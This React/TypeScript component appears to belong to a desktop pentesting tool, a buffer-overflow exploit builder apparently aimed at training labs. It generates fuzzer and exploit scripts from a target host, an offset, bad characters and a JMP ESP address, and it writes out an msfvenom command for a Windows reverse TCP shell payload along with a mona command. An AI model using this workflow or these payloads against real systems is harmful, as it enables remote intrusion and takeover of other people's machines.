import { useMemo, useState } from "react"
import { useTranslation } from "react-i18next"
import { open } from "@tauri-apps/plugin-dialog"
import { Copy, Save } from "lucide-react"
import { api } from "../../lib/api"
import { errorMessage } from "../../lib/errors"
import { useApp } from "../../store/app"
import {
  patternCreate, patternOffset, parseBadChars, goodBytes,
  toPython, toCArray, badCharString, fuzzerScript, exploitScript,
} from "./overflow"
import { ToastFn } from "../shell/Toast"

export default function OverflowView({ onToast }: { onToast: ToastFn }) {
  const { t } = useTranslation()
  const settings = useApp((s) => s.settings)
  const lhost = settings?.lhost ?? ""
  const lport = settings?.lport ?? ""

  const [target, setTarget] = useState("")
  const [port, setPort] = useState("")
  const [prefix, setPrefix] = useState("")
  const [patLen, setPatLen] = useState(2000)
  const [eip, setEip] = useState("")
  const [exclude, setExclude] = useState("00")
  const [offset, setOffset] = useState(0)
  const [retAddr, setRetAddr] = useState("")
  const [nops, setNops] = useState(16)

  const pattern = useMemo(() => patternCreate(patLen), [patLen])
  const found = useMemo(() => (eip.trim() ? patternOffset(eip, patLen) : -1), [eip, patLen])
  const excluded = useMemo(() => parseBadChars(exclude), [exclude])
  const good = useMemo(() => goodBytes(excluded), [excluded])
  const badStr = useMemo(() => badCharString(excluded), [excluded])

  const fuzzer = useMemo(() => fuzzerScript(target, port, prefix), [target, port, prefix])
  const exploit = useMemo(
    () => exploitScript({ target, port, prefix, offset, retAddr, nops, badChars: badStr }),
    [target, port, prefix, offset, retAddr, nops, badStr]
  )
  const msfCmd = `msfvenom -p windows/shell_reverse_tcp LHOST=${lhost || "LHOST"} LPORT=${lport || "LPORT"} EXITFUNC=thread -b "${badStr}" -f python -v shellcode`
  const monaJmp = `!mona jmp -r esp -cpb "${badStr}"`

  const copy = (text: string) => {
    void navigator.clipboard.writeText(text)
    onToast(t("overflow.copied"))
  }
  const saveFile = async (name: string, content: string) => {
    const dir = await open({ directory: true })
    if (typeof dir !== "string") return
    const result = await api.exportData(dir, name, content)
    if (result.status === "error") {
      onToast(errorMessage(result.error), "error")
      return
    }
    onToast(t("overflow.saved", { path: result.data }))
  }

  return (
    <div className="overflow-view">
      <div className="panel">
        <div className="surface-head">
          <strong>{t("overflow.target")}</strong>
          <span className="spacer" />
          <button onClick={() => copy(fuzzer)}><Copy size={13} /> {t("overflow.copyFuzzer")}</button>
          <button onClick={() => saveFile("fuzz.py", fuzzer)}><Save size={13} /> fuzz.py</button>
        </div>
        <div className="ovf-row">
          <label>{t("overflow.host")}</label>
          <input className="mono" value={target} onChange={(e) => setTarget(e.target.value)} placeholder="10.0.0.5" />
          <label>{t("overflow.port")}</label>
          <input className="mono" value={port} onChange={(e) => setPort(e.target.value)} placeholder="9999" />
        </div>
        <div className="ovf-row">
          <label>{t("overflow.prefix")}</label>
          <input className="mono" value={prefix} onChange={(e) => setPrefix(e.target.value)} placeholder="TRUN /.:/ " />
        </div>
      </div>

      <div className="panel">
        <div className="surface-head">
          <strong>{t("overflow.pattern")}</strong>
          <span className="spacer" />
          <label>{t("overflow.length")}</label>
          <input className="mono ovf-num" type="number" value={patLen} onChange={(e) => setPatLen(Number(e.target.value) || 0)} />
          <button onClick={() => copy(pattern)}><Copy size={13} /> {t("overflow.copyPattern")}</button>
        </div>
        <div className="ovf-row">
          <label>EIP</label>
          <input className="mono" value={eip} onChange={(e) => setEip(e.target.value)} placeholder="0x41306141" />
          <span className="ovf-result">
            {eip.trim() === "" ? "" : found >= 0 ? t("overflow.offsetIs", { n: found }) : t("overflow.notFound")}
          </span>
          <button disabled={found < 0} onClick={() => setOffset(found)}>{t("overflow.useOffset")}</button>
        </div>
      </div>

      <div className="panel">
        <div className="surface-head">
          <strong>{t("overflow.badchars")}</strong>
          <span className="spacer" />
          <span className="hint">{t("overflow.monaCompare")}</span>
        </div>
        <div className="ovf-row">
          <label>{t("overflow.exclude")}</label>
          <input className="mono" value={exclude} onChange={(e) => setExclude(e.target.value)} placeholder="00 0a 0d" />
          <span className="hint">{t("overflow.byteCount", { n: good.length })}</span>
        </div>
        <pre className="ovf-out mono">{toPython(good)}</pre>
        <div className="ovf-actions">
          <button onClick={() => copy(toPython(good))}><Copy size={13} /> python</button>
          <button onClick={() => copy(toCArray(good))}><Copy size={13} /> C</button>
        </div>
      </div>

      <div className="panel">
        <div className="surface-head"><strong>{t("overflow.shellcode")}</strong></div>
        <pre className="ovf-out mono">{msfCmd}</pre>
        <div className="ovf-actions">
          <button onClick={() => copy(msfCmd)}><Copy size={13} /> {t("overflow.copyMsf")}</button>
          <span className="hint mono">{monaJmp}</span>
          <button className="icon-btn" title={t("overflow.copyMona")} onClick={() => copy(monaJmp)}><Copy size={13} /></button>
        </div>
      </div>

      <div className="panel">
        <div className="surface-head">
          <strong>{t("overflow.exploit")}</strong>
          <span className="spacer" />
          <button onClick={() => copy(exploit)}><Copy size={13} /> {t("overflow.copyExploit")}</button>
          <button onClick={() => saveFile("exploit.py", exploit)}><Save size={13} /> exploit.py</button>
        </div>
        <div className="ovf-row">
          <label>{t("overflow.offset")}</label>
          <input className="mono ovf-num" type="number" value={offset} onChange={(e) => setOffset(Number(e.target.value) || 0)} />
          <label>JMP ESP</label>
          <input className="mono" value={retAddr} onChange={(e) => setRetAddr(e.target.value)} placeholder="0x625011af" />
          <label>NOPs</label>
          <input className="mono ovf-num" type="number" value={nops} onChange={(e) => setNops(Number(e.target.value) || 0)} />
        </div>
        <pre className="ovf-out mono">{exploit}</pre>
      </div>
    </div>
  )
}
